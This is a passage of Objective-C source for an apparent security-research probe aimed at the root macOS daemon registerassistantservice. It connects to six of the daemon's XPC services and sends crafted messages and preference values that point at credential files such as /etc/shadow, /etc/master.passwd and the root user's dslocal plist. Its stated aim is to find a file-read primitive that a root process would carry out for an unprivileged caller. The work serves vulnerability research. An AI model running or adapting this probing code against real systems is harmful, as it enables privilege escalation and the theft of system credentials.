/*
 * register_xpc_probe.m — registerassistantservice File Oracle / File Read Probe
 *
 * Probes all 6 MachServices of registerassistantservice for:
 * 1. XPC connection acceptance (NSXPCConnection + raw xpc_connection)
 * 2. File path oracle via get-preference-image (preference-image-url)
 * 3. Preference-triggered file reads (camera history with crafted paths)
 * 4. Continuity audio file operations
 * 5. Extension registration path processing
 *
 * The daemon runs as root with (allow file-read*) unfiltered in sandbox.
 * If we can trigger it to read a user-controlled path, that's a file read primitive.
 *
 * Build: clang -o register_xpc_probe register_xpc_probe.m \
 *        -framework Foundation -framework CoreMediaIO -framework CoreMedia \
 *        -framework CoreVideo -framework IOSurface -lobjc -fobjc-arc -arch arm64
 */

#import <Foundation/Foundation.h>
#include <xpc/xpc.h>
#include <objc/runtime.h>
#include <dlfcn.h>
#include <stdio.h>
#include <mach/mach.h>
#include <bsm/libbsm.h>

static FILE *g_log = NULL;

static void logMsg(const char *fmt, ...) {
    va_list ap;
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    if (g_log) {
        va_start(ap, fmt);
        vfprintf(g_log, fmt, ap);
        va_end(ap);
        fflush(g_log);
    }
}

/* ================================================================
 * TASK 1: Probe all 6 XPC endpoints (NSXPCConnection + raw xpc)
 * ================================================================ */

static void probeXPCEndpointNSXPC(const char *service) {
    logMsg("  [NSXPC] %s: ", service);
    NSString *svcName = [NSString stringWithUTF8String:service];

    NSXPCConnection *conn = [[NSXPCConnection alloc] initWithMachServiceName:svcName options:0];
    if (!conn) { logMsg("FAILED to create\n"); return; }

    __block NSString *result = @"TIMEOUT";
    __block BOOL done = NO;

    conn.invalidationHandler = ^{ if (!done) { result = @"INVALIDATED"; done = YES; } };
    conn.interruptionHandler = ^{ if (!done) { result = @"INTERRUPTED"; done = YES; } };
    conn.remoteObjectInterface = [NSXPCInterface interfaceWithProtocol:@protocol(NSObject)];
    [conn resume];

    id proxy = [conn remoteObjectProxyWithErrorHandler:^(NSError *error) {
        result = [NSString stringWithFormat:@"ERROR: %@", [error localizedDescription]];
        done = YES;
    }];

    @try {
        (void)[proxy description];
        result = @"CONNECTED+reply";
        done = YES;
    } @catch (NSException *e) {
        result = [NSString stringWithFormat:@"EXCEPTION: %@", [e reason]];
        done = YES;
    }

    [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.5]];
    logMsg("%s\n", [result UTF8String]);
    [conn invalidate];
}

static void probeXPCEndpointRaw(const char *service) {
    logMsg("  [RAW]   %s: ", service);

    xpc_connection_t conn = xpc_connection_create_mach_service(service, NULL, 0);
    if (!conn) { logMsg("FAILED to create\n"); return; }

    __block NSString *result = @"TIMEOUT";
    __block BOOL done = NO;

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {
        if (event == XPC_ERROR_CONNECTION_INTERRUPTED) {
            result = @"INTERRUPTED";
            done = YES;
        } else if (event == XPC_ERROR_CONNECTION_INVALID) {
            result = @"INVALID";
            done = YES;
        } else if (xpc_get_type(event) == XPC_TYPE_DICTIONARY) {
            result = [NSString stringWithFormat:@"REPLY: %s", xpc_copy_description(event)];
            done = YES;
        }
    });

    xpc_connection_resume(conn);

    /* Send a minimal test message */
    xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
    xpc_dictionary_set_string(msg, "MessageType", "list");

    xpc_connection_send_message_with_reply(conn, msg, dispatch_get_main_queue(),
        ^(xpc_object_t reply) {
            if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                if (reply == XPC_ERROR_CONNECTION_INTERRUPTED)
                    result = @"REPLY_INTERRUPTED";
                else if (reply == XPC_ERROR_CONNECTION_INVALID)
                    result = @"REPLY_INVALID";
                else
                    result = @"REPLY_ERROR";
            } else {
                result = [NSString stringWithFormat:@"REPLY: %s", xpc_copy_description(reply)];
            }
            done = YES;
        });

    /* Run loop to collect reply */
    NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:2.0];
    while (!done && [[NSDate date] compare:deadline] == NSOrderedAscending) {
        [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
    }

    logMsg("%s\n", [result UTF8String]);
    xpc_connection_cancel(conn);
}

static void probeAllEndpoints(void) {
    logMsg("\n========================================\n");
    logMsg("TASK 1: XPC Endpoint Probe (all 6 services)\n");
    logMsg("========================================\n\n");

    const char *services[] = {
        "com.apple.cmio.registerassistantservice",
        "com.apple.cmio.registerassistantservice.system-extensions",
        "com.apple.cmio.registerassistantservice.usernotification",
        "com.apple.cmio.system-extensions",
        "com.apple.continuitycaptureaudio.providerhelper.xpc",
        "com.apple.continuitycaptureaudio.receiverhelper.xpc",
        NULL
    };

    for (int i = 0; services[i]; i++) {
        probeXPCEndpointNSXPC(services[i]);
        probeXPCEndpointRaw(services[i]);
        logMsg("\n");
    }
}

/* ================================================================
 * TASK 2: Test get-preference-image (FILE READ PRIMITIVE)
 *
 * The binary has:
 *   get-preference-image
 *   preference-image-url
 *   preference-image-fill-width
 *   preference-image-fill-height
 *   _createPixelBufferForURL:fillWidth:fillHeight:
 *   imageWithContentsOfURL:
 *
 * This reads a file from a URL and creates a pixel buffer.
 * If we can control the URL, the root daemon reads our file.
 * ================================================================ */

static void testGetPreferenceImage(void) {
    logMsg("\n========================================\n");
    logMsg("TASK 2: get-preference-image File Read Test\n");
    logMsg("========================================\n\n");

    /* Connect to registerassistantservice.system-extensions */
    const char *service = "com.apple.cmio.registerassistantservice";
    xpc_connection_t conn = xpc_connection_create_mach_service(service, NULL, 0);
    if (!conn) { logMsg("  [-] Cannot connect to %s\n", service); return; }

    __block BOOL gotReply = NO;

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {
        if (event == XPC_ERROR_CONNECTION_INTERRUPTED) {
            logMsg("  [!] Connection interrupted\n");
        } else if (event == XPC_ERROR_CONNECTION_INVALID) {
            logMsg("  [!] Connection invalid\n");
        }
    });

    xpc_connection_resume(conn);

    /* Test paths for file oracle */
    const char *testPaths[] = {
        "/etc/passwd",
        "/etc/hosts",
        "/private/var/db/dslocal/nodes/Default/users/root.plist",
        "/Library/Preferences/SystemConfiguration/preferences.plist",
        "/tmp/nonexistent_cmio_test_file.png",
        "file:///etc/passwd",
        "file:///etc/hosts",
        NULL
    };

    /* Test 1: get-preference-image with preference-image-url */
    for (int i = 0; testPaths[i]; i++) {
        logMsg("  Testing get-preference-image with URL: %s\n", testPaths[i]);

        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "get-preference-image");
        xpc_dictionary_set_string(msg, "preference-image-url", testPaths[i]);
        xpc_dictionary_set_int64(msg, "preference-image-fill-width", 100);
        xpc_dictionary_set_int64(msg, "preference-image-fill-height", 100);
        /* Also try with a preference key in case it reads from there */
        xpc_dictionary_set_string(msg, "preference-key", "CameraHistoryEnabled");

        __block NSString *result = @"TIMEOUT";
        __block BOOL done = NO;

        xpc_connection_send_message_with_reply(conn, msg, dispatch_get_main_queue(),
            ^(xpc_object_t reply) {
                if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                    result = @"ERROR";
                } else {
                    result = [NSString stringWithFormat:@"%s", xpc_copy_description(reply)];
                    /* Check if there's an IOSurface or data in the reply */
                    size_t numKeys = 0;
                    xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
                        logMsg("    reply key: %s type: %s\n", key, xpc_type_get_name(xpc_get_type(value)));
                        return true;
                    });
                }
                done = YES;
            });

        NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:2.0];
        while (!done && [[NSDate date] compare:deadline] == NSOrderedAscending) {
            [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
        }

        logMsg("    Result: %s\n\n", [result UTF8String]);
    }

    /* Test 2: Try through the extension endpoint */
    const char *extService = "com.apple.cmio.registerassistantservice.system-extensions";
    xpc_connection_t extConn = xpc_connection_create_mach_service(extService, NULL, 0);
    if (extConn) {
        xpc_connection_set_event_handler(extConn, ^(xpc_object_t event) {});
        xpc_connection_resume(extConn);

        logMsg("  Testing get-preference-image via system-extensions endpoint\n");
        for (int i = 0; testPaths[i] && i < 3; i++) {
            xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_string(msg, "MessageType", "get-preference-image");
            xpc_dictionary_set_string(msg, "preference-image-url", testPaths[i]);
            xpc_dictionary_set_int64(msg, "preference-image-fill-width", 100);
            xpc_dictionary_set_int64(msg, "preference-image-fill-height", 100);

            __block BOOL done = NO;
            __block NSString *result = @"TIMEOUT";

            xpc_connection_send_message_with_reply(extConn, msg, dispatch_get_main_queue(),
                ^(xpc_object_t reply) {
                    if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                        result = @"ERROR";
                    } else {
                        result = [NSString stringWithFormat:@"%s", xpc_copy_description(reply)];
                    }
                    done = YES;
                });

            NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:2.0];
            while (!done && [[NSDate date] compare:deadline] == NSOrderedAscending) {
                [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
            }
            logMsg("    %s -> %s\n", testPaths[i], [result UTF8String]);
        }
        xpc_connection_cancel(extConn);
    }

    xpc_connection_cancel(conn);
}

/* ================================================================
 * TASK 2b: Test get-preference-value / set-preference-value
 *
 * These XPC messages let extensions read/write preferences.
 * Can we use them to read preference files from arbitrary paths?
 * ================================================================ */

static void testPreferenceValueOps(void) {
    logMsg("\n========================================\n");
    logMsg("TASK 2b: Preference Value XPC Operations\n");
    logMsg("========================================\n\n");

    const char *service = "com.apple.cmio.registerassistantservice";
    xpc_connection_t conn = xpc_connection_create_mach_service(service, NULL, 0);
    if (!conn) { logMsg("  [-] Cannot connect\n"); return; }

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
    xpc_connection_resume(conn);

    /* Test message types from the binary strings */
    const char *msgTypes[] = {
        "list",
        "endpoints",
        "get-preference-domain",
        "get-preference-value",
        "set-preference-value",
        "get-wildcard-preference-value",
        "set-wildcard-preference-value",
        "observe-preference-key",
        "unobserve-preference-key",
        "update-camera-history-key",
        "update-camera-override-history-key",
        "update-camera-override-history-eligibility-key",
        "get-camera-history-downplay-override-list-key",
        "get-ineligible-to-particpate-in-overriding-list-key",
        "publish-frame-sender-endpoint",
        "suppress-frame-sender-endpoint",
        "all-endpoint-uids",
        "observe-frame-sender-endpoints",
        "get-preference-image",
        NULL
    };

    for (int i = 0; msgTypes[i]; i++) {
        logMsg("  MessageType: %s\n", msgTypes[i]);

        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", msgTypes[i]);

        /* Add common keys that might be needed */
        xpc_dictionary_set_string(msg, "preference-key", "CameraHistoryEnabled");
        xpc_dictionary_set_string(msg, "preference-value", "1");
        xpc_dictionary_set_string(msg, "bundle_id", "com.apple.cmio.test");

        __block BOOL done = NO;
        __block NSString *result = @"TIMEOUT";

        xpc_connection_send_message_with_reply(conn, msg, dispatch_get_main_queue(),
            ^(xpc_object_t reply) {
                if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                    if (reply == XPC_ERROR_CONNECTION_INTERRUPTED)
                        result = @"INTERRUPTED";
                    else
                        result = @"ERROR";
                } else {
                    const char *desc = xpc_copy_description(reply);
                    result = [NSString stringWithFormat:@"%s", desc];
                    /* Enumerate reply keys */
                    if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
                        xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
                            logMsg("    reply[%s] = %s\n", key, xpc_type_get_name(xpc_get_type(value)));
                            return true;
                        });
                    }
                }
                done = YES;
            });

        NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:1.5];
        while (!done && [[NSDate date] compare:deadline] == NSOrderedAscending) {
            [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
        }

        logMsg("    -> %s\n\n", [result UTF8String]);
    }

    xpc_connection_cancel(conn);
}

/* ================================================================
 * TASK 3: Preference-triggered file reads
 *
 * Write crafted file paths to CMIO preferences to see if the daemon
 * reads them and leaks file existence / content in logs or behavior.
 * ================================================================ */

static void testPreferenceTriggeredReads(void) {
    logMsg("\n========================================\n");
    logMsg("TASK 3: Preference-Triggered File Read Tests\n");
    logMsg("========================================\n\n");

    /* Write various path values to CMIO prefs and observe daemon behavior */
    struct {
        const char *key;
        const char *value;
        const char *desc;
    } tests[] = {
        { "camera-override-history-set-override", "/etc/passwd",
          "camera override to /etc/passwd" },
        { "camera-override-history-update-history", "/private/var/db/dslocal/nodes/Default/users/root.plist",
          "camera history to dslocal root.plist" },
        { "CameraOverrideHistoryEnabled", "1",
          "enable override history" },
        { "CameraHistoryEnabled", "1",
          "enable camera history" },
        { "AllowScreenCaptureDevices", "1",
          "enable screen capture devices" },
        { NULL, NULL, NULL }
    };

    for (int i = 0; tests[i].key; i++) {
        logMsg("  Test: %s\n", tests[i].desc);
        logMsg("    Key: %s = %s\n", tests[i].key, tests[i].value);

        CFStringRef cfKey = CFStringCreateWithCString(NULL, tests[i].key, kCFStringEncodingUTF8);
        CFStringRef cfVal = CFStringCreateWithCString(NULL, tests[i].value, kCFStringEncodingUTF8);

        CFPreferencesSetValue(cfKey, cfVal, CFSTR("com.apple.cmio"),
                              kCFPreferencesCurrentUser, kCFPreferencesAnyHost);
        BOOL synced = CFPreferencesSynchronize(CFSTR("com.apple.cmio"),
                                               kCFPreferencesCurrentUser, kCFPreferencesAnyHost);
        logMsg("    Sync: %s\n", synced ? "OK" : "FAILED");

        /* Read back */
        CFPropertyListRef readBack = CFPreferencesCopyValue(cfKey, CFSTR("com.apple.cmio"),
                                                             kCFPreferencesCurrentUser, kCFPreferencesAnyHost);
        if (readBack) {
            logMsg("    Read back: %s\n",
                   [(__bridge NSString *)readBack UTF8String]);
            CFRelease(readBack);
        } else {
            logMsg("    Read back: (nil)\n");
        }

        CFRelease(cfKey);
        CFRelease(cfVal);
        logMsg("\n");
    }

    /* Now try to trigger the daemon to read these prefs via XPC */
    logMsg("  Triggering daemon via get-preference-value XPC...\n");
    const char *service = "com.apple.cmio.registerassistantservice";
    xpc_connection_t conn = xpc_connection_create_mach_service(service, NULL, 0);
    if (!conn) { logMsg("  [-] Cannot connect\n"); return; }

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
    xpc_connection_resume(conn);

    /* Ask daemon to read each preference value back */
    const char *prefKeys[] = {
        "camera-override-history-set-override",
        "camera-override-history-update-history",
        "CameraOverrideHistoryEnabled",
        "CameraHistoryEnabled",
        "AllowScreenCaptureDevices",
        NULL
    };

    for (int i = 0; prefKeys[i]; i++) {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "get-preference-value");
        xpc_dictionary_set_string(msg, "preference-key", prefKeys[i]);

        __block BOOL done = NO;
        __block NSString *result = @"TIMEOUT";

        xpc_connection_send_message_with_reply(conn, msg, dispatch_get_main_queue(),
            ^(xpc_object_t reply) {
                if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                    result = @"ERROR";
                } else {
                    const char *desc = xpc_copy_description(reply);
                    result = [NSString stringWithFormat:@"%s", desc];
                    if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
                        xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
                            logMsg("      reply[%s] = type:%s\n", key,
                                   xpc_type_get_name(xpc_get_type(value)));
                            if (xpc_get_type(value) == XPC_TYPE_STRING) {
                                logMsg("        value: %s\n", xpc_dictionary_get_string(reply, key));
                            }
                            return true;
                        });
                    }
                }
                done = YES;
            });

        NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:2.0];
        while (!done && [[NSDate date] compare:deadline] == NSOrderedAscending) {
            [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
        }

        logMsg("    %s -> %s\n\n", prefKeys[i], [result UTF8String]);
    }

    /* Also try update-camera-history-key and update-camera-override-history-key */
    logMsg("  Testing update-camera-history-key with path values...\n");

    const char *updateMsgTypes[] = {
        "update-camera-history-key",
        "update-camera-override-history-key",
        "update-camera-override-history-eligibility-key",
        NULL
    };

    for (int i = 0; updateMsgTypes[i]; i++) {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", updateMsgTypes[i]);
        /* Inject a path as camera info */
        xpc_dictionary_set_string(msg, "DeviceUID", "/etc/passwd");
        xpc_dictionary_set_string(msg, "CreatorID", "/private/var/db/dslocal");
        xpc_dictionary_set_int64(msg, "camera-history-max-length", 100);
        xpc_dictionary_set_bool(msg, "camera-history-camera-can-be-in-override-list", true);
        xpc_dictionary_set_string(msg, "camera-override-history-set-override", "/etc/shadow");
        xpc_dictionary_set_string(msg, "camera-history-override-changed-value", "/etc/master.passwd");

        __block BOOL done = NO;
        __block NSString *result = @"TIMEOUT";

        xpc_connection_send_message_with_reply(conn, msg, dispatch_get_main_queue(),
            ^(xpc_object_t reply) {
                if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                    result = @"ERROR";
                } else {
                    const char *desc = xpc_copy_description(reply);
                    result = [NSString stringWithFormat:@"%s", desc];
                    if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
                        xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
                            logMsg("      reply[%s] = type:%s\n", key,
                                   xpc_type_get_name(xpc_get_type(value)));
                            return true;
                        });
                    }
                }
                done = YES;
            });

        NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:2.0];
        while (!done && [[NSDate date] compare:deadline] == NSOrderedAscending) {
            [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
        }

        logMsg("    %s -> %s\n\n", updateMsgTypes[i], [result UTF8String]);
    }

    /* Clean up injected preferences */
    logMsg("  Cleaning up injected preferences...\n");
    for (int i = 0; tests[i].key; i++) {
        CFStringRef cfKey = CFStringCreateWithCString(NULL, tests[i].key, kCFStringEncodingUTF8);
        CFPreferencesSetValue(cfKey, NULL, CFSTR("com.apple.cmio"),
                              kCFPreferencesCurrentUser, kCFPreferencesAnyHost);
        CFRelease(cfKey);
    }
    CFPreferencesSynchronize(CFSTR("com.apple.cmio"),
                             kCFPreferencesCurrentUser, kCFPreferencesAnyHost);
    logMsg("  Cleanup done.\n");

    xpc_connection_cancel(conn);
}

/* ================================================================
 * TASK 4: Continuity Audio XPC file operation tests
 * ================================================================ */

static void testContinuityAudioFileOps(void) {
    logMsg("\n========================================\n");
    logMsg("TASK 4: Continuity Audio XPC File Operations\n");
    logMsg("========================================\n\n");

    static const char *audioServices[] = {
        "com.apple.continuitycaptureaudio.providerhelper.xpc",
        "com.apple.continuitycaptureaudio.receiverhelper.xpc",
        NULL
    };

    for (int s = 0; audioServices[s]; s++) {
        const char *svcName = audioServices[s];
        logMsg("  Service: %s\n", svcName);

        xpc_connection_t conn = xpc_connection_create_mach_service(audioServices[s], NULL, 0);
        if (!conn) { logMsg("    [-] Cannot create connection\n"); continue; }

        __block BOOL connected = YES;
        xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {
            if (event == XPC_ERROR_CONNECTION_INTERRUPTED) {
                logMsg("    [!] %s: connection interrupted\n", svcName);
                connected = NO;
            }
        });
        xpc_connection_resume(conn);

        /* Test various message types that might trigger file operations */
        struct {
            const char *msgType;
            const char *extraKey;
            const char *extraVal;
        } audioTests[] = {
            { "startStreamingForAudioDeviceUID:options:", "audioDeviceUID", "/etc/passwd" },
            { "startStreaming", "devicePath", "/etc/passwd" },
            { "registerDevice", "devicePath", "/etc/hosts" },
            { "loadConfiguration", "configPath", "/etc/passwd" },
            { "list", NULL, NULL },
            { NULL, NULL, NULL }
        };

        for (int t = 0; audioTests[t].msgType && connected; t++) {
            xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
            xpc_dictionary_set_string(msg, "MessageType", audioTests[t].msgType);
            if (audioTests[t].extraKey) {
                xpc_dictionary_set_string(msg, audioTests[t].extraKey, audioTests[t].extraVal);
            }

            __block BOOL done = NO;
            __block NSString *result = @"TIMEOUT";

            xpc_connection_send_message_with_reply(conn, msg, dispatch_get_main_queue(),
                ^(xpc_object_t reply) {
                    if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                        result = @"ERROR";
                    } else {
                        const char *desc = xpc_copy_description(reply);
                        result = [NSString stringWithFormat:@"%s", desc];
                        if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
                            xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
                                logMsg("      reply[%s] = %s\n", key,
                                       xpc_type_get_name(xpc_get_type(value)));
                                return true;
                            });
                        }
                    }
                    done = YES;
                });

            NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:1.5];
            while (!done && [[NSDate date] compare:deadline] == NSOrderedAscending) {
                [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
            }

            logMsg("    %s -> %s\n", audioTests[t].msgType, [result UTF8String]);
        }

        xpc_connection_cancel(conn);
        logMsg("\n");
    }
}

/* ================================================================
 * TASK 5: Extension registration path processing
 *
 * The daemon processes paths from:
 * - listener:validateExtension:atTemporaryBundleURL:replyHandler:
 * - CFBundleCreateBundlesFromDirectory
 * - SYSEXT_CANNOT_READ_BUNDLE error suggests path validation
 *
 * Try to trigger path-based operations through registration messages.
 * ================================================================ */

static void testExtensionPathProcessing(void) {
    logMsg("\n========================================\n");
    logMsg("TASK 5: Extension Registration Path Processing\n");
    logMsg("========================================\n\n");

    /* Connect to extension service */
    const char *service = "com.apple.cmio.registerassistantservice.system-extensions";
    xpc_connection_t conn = xpc_connection_create_mach_service(service, NULL, 0);
    if (!conn) { logMsg("  [-] Cannot connect\n"); return; }

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {
        if (event == XPC_ERROR_CONNECTION_INTERRUPTED) {
            logMsg("  [!] Connection interrupted\n");
        }
    });
    xpc_connection_resume(conn);

    /* Try to register an extension with a path to a sensitive file */
    logMsg("  Test: Register extension with crafted bundle path\n");

    struct {
        const char *msgType;
        const char *desc;
    } extTests[] = {
        { "list", "List registered extensions" },
        { "endpoints", "List endpoints" },
        { "extension", "Query extension info" },
        { "call", "Call extension method" },
        { "register", "Register extension" },
        { NULL, NULL }
    };

    for (int i = 0; extTests[i].msgType; i++) {
        logMsg("  %s (%s):\n", extTests[i].msgType, extTests[i].desc);

        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", extTests[i].msgType);
        xpc_dictionary_set_string(msg, "bundle-id", "com.research.test");
        xpc_dictionary_set_string(msg, "bundle_id", "com.research.test");
        xpc_dictionary_set_string(msg, "extension", "com.research.test.camera");

        /* Add crafted bundle info with path */
        xpc_object_t bundleInfo = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(bundleInfo, "CFBundleIdentifier", "com.research.test");
        xpc_dictionary_set_string(bundleInfo, "CMIOExtensionMachServiceName", "com.research.test.mach");
        xpc_dictionary_set_string(bundleInfo, "path", "/etc/passwd");
        xpc_dictionary_set_value(msg, "bundle-info", bundleInfo);

        /* Also try endpoint */
        xpc_dictionary_set_string(msg, "mach-o-uuid", "00000000-0000-0000-0000-000000000000");
        xpc_dictionary_set_bool(msg, "always_use_extension_proxy", true);

        __block BOOL done = NO;
        __block NSString *result = @"TIMEOUT";

        xpc_connection_send_message_with_reply(conn, msg, dispatch_get_main_queue(),
            ^(xpc_object_t reply) {
                if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                    if (reply == XPC_ERROR_CONNECTION_INTERRUPTED)
                        result = @"INTERRUPTED";
                    else
                        result = @"ERROR";
                } else {
                    const char *desc = xpc_copy_description(reply);
                    result = [NSString stringWithFormat:@"%s", desc];
                    if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
                        xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
                            logMsg("    reply[%s] = %s", key,
                                   xpc_type_get_name(xpc_get_type(value)));
                            if (xpc_get_type(value) == XPC_TYPE_STRING) {
                                logMsg(" = \"%s\"", xpc_dictionary_get_string(reply, key));
                            } else if (xpc_get_type(value) == XPC_TYPE_INT64) {
                                logMsg(" = %lld", xpc_dictionary_get_int64(reply, key));
                            } else if (xpc_get_type(value) == XPC_TYPE_BOOL) {
                                logMsg(" = %s", xpc_dictionary_get_bool(reply, key) ? "true" : "false");
                            }
                            logMsg("\n");
                            return true;
                        });
                    }
                }
                done = YES;
            });

        NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:2.0];
        while (!done && [[NSDate date] compare:deadline] == NSOrderedAscending) {
            [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
        }

        logMsg("    Result: %s\n\n", [result UTF8String]);
    }

    /* Test user notification service for path-based operations */
    logMsg("  Testing usernotification endpoint for path handling...\n");
    const char *notifService = "com.apple.cmio.registerassistantservice.usernotification";
    xpc_connection_t notifConn = xpc_connection_create_mach_service(notifService, NULL, 0);
    if (notifConn) {
        xpc_connection_set_event_handler(notifConn, ^(xpc_object_t event) {});
        xpc_connection_resume(notifConn);

        /* Try creating a notification with path-based content */
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "notifications-param-message-type", "notifications-msgtype-create");
        xpc_dictionary_set_int64(msg, "notifications-param-timeout", 0);
        xpc_dictionary_set_int64(msg, "notifications-param-flags", 0);

        /* Build dictionary parameter with path */
        xpc_object_t notifDict = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(notifDict, "IconPath", "/etc/passwd");
        xpc_dictionary_set_string(notifDict, "IconURL", "file:///etc/passwd");

        /* Convert to XPC-friendly format */
        xpc_dictionary_set_value(msg, "notifications-param-dictionary", notifDict);

        __block BOOL done = NO;
        __block NSString *result = @"TIMEOUT";

        xpc_connection_send_message_with_reply(notifConn, msg, dispatch_get_main_queue(),
            ^(xpc_object_t reply) {
                if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                    result = @"ERROR";
                } else {
                    result = [NSString stringWithFormat:@"%s", xpc_copy_description(reply)];
                    if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
                        xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
                            logMsg("    notif reply[%s] = %s\n", key,
                                   xpc_type_get_name(xpc_get_type(value)));
                            return true;
                        });
                    }
                }
                done = YES;
            });

        NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:2.0];
        while (!done && [[NSDate date] compare:deadline] == NSOrderedAscending) {
            [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
        }

        logMsg("    Notification result: %s\n", [result UTF8String]);
        xpc_connection_cancel(notifConn);
    }

    xpc_connection_cancel(conn);
}

/* ================================================================
 * TASK 2c: Disassemble key methods for file read analysis
 * ================================================================ */

static void analyzeFileReadMethods(void) {
    logMsg("\n========================================\n");
    logMsg("TASK 2c: File Read Method Analysis\n");
    logMsg("========================================\n\n");

    /* Check what the extension endpoint exposes via preference-domain */
    const char *service = "com.apple.cmio.registerassistantservice";
    xpc_connection_t conn = xpc_connection_create_mach_service(service, NULL, 0);
    if (!conn) { logMsg("  [-] Cannot connect\n"); return; }

    xpc_connection_set_event_handler(conn, ^(xpc_object_t event) {});
    xpc_connection_resume(conn);

    /* get-preference-domain: the daemon returns a preference domain
     * based on the calling process's audit token. This could leak
     * container paths. */
    logMsg("  Testing get-preference-domain...\n");
    {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "get-preference-domain");

        __block BOOL done = NO;
        xpc_connection_send_message_with_reply(conn, msg, dispatch_get_main_queue(),
            ^(xpc_object_t reply) {
                if (xpc_get_type(reply) == XPC_TYPE_ERROR) {
                    logMsg("    ERROR\n");
                } else if (xpc_get_type(reply) == XPC_TYPE_DICTIONARY) {
                    xpc_dictionary_apply(reply, ^bool(const char *key, xpc_object_t value) {
                        logMsg("    [%s] = ", key);
                        if (xpc_get_type(value) == XPC_TYPE_STRING) {
                            logMsg("\"%s\"", xpc_dictionary_get_string(reply, key));
                        } else if (xpc_get_type(value) == XPC_TYPE_DATA) {
                            logMsg("<data len=%zu>", xpc_data_get_length(value));
                        } else {
                            logMsg("%s", xpc_type_get_name(xpc_get_type(value)));
                        }
                        logMsg("\n");
                        return true;
                    });
                } else {
                    logMsg("    Type: %s\n", xpc_type_get_name(xpc_get_type(reply)));
                }
                done = YES;
            });

        NSDate *deadline = [NSDate dateWithTimeIntervalSinceNow:2.0];
        while (!done && [[NSDate date] compare:deadline] == NSOrderedAscending) {
            [[NSRunLoop currentRunLoop] runUntilDate:[NSDate dateWithTimeIntervalSinceNow:0.1]];
        }
    }

    /* Test get-preference-value with various keys */
    logMsg("\n  Testing get-preference-value with known keys...\n");
    static const char *keys[] = {
        "AllowScreenCaptureDevices",
        "OverrideRanking",
        "kSOLegacyCameraPluginsWithoutSWCameraIndication",
        "CMCaptureFrameSenderEndpoints",
        "boot-time",
        "uids-for-extension-labels",
        "camera-history-downplay-override-list",
        "camera-histories-updated-with-overriding-camera",
        "non-streaming-proxy-fronted-pids",
        "process-group-records",
        NULL
    };

    for (int i = 0; keys[i]; i++) {
        xpc_object_t msg = xpc_dictionary_create(NULL, NULL, 0);
        xpc_dictionary_set_string(msg, "MessageType", "get-preference-value");
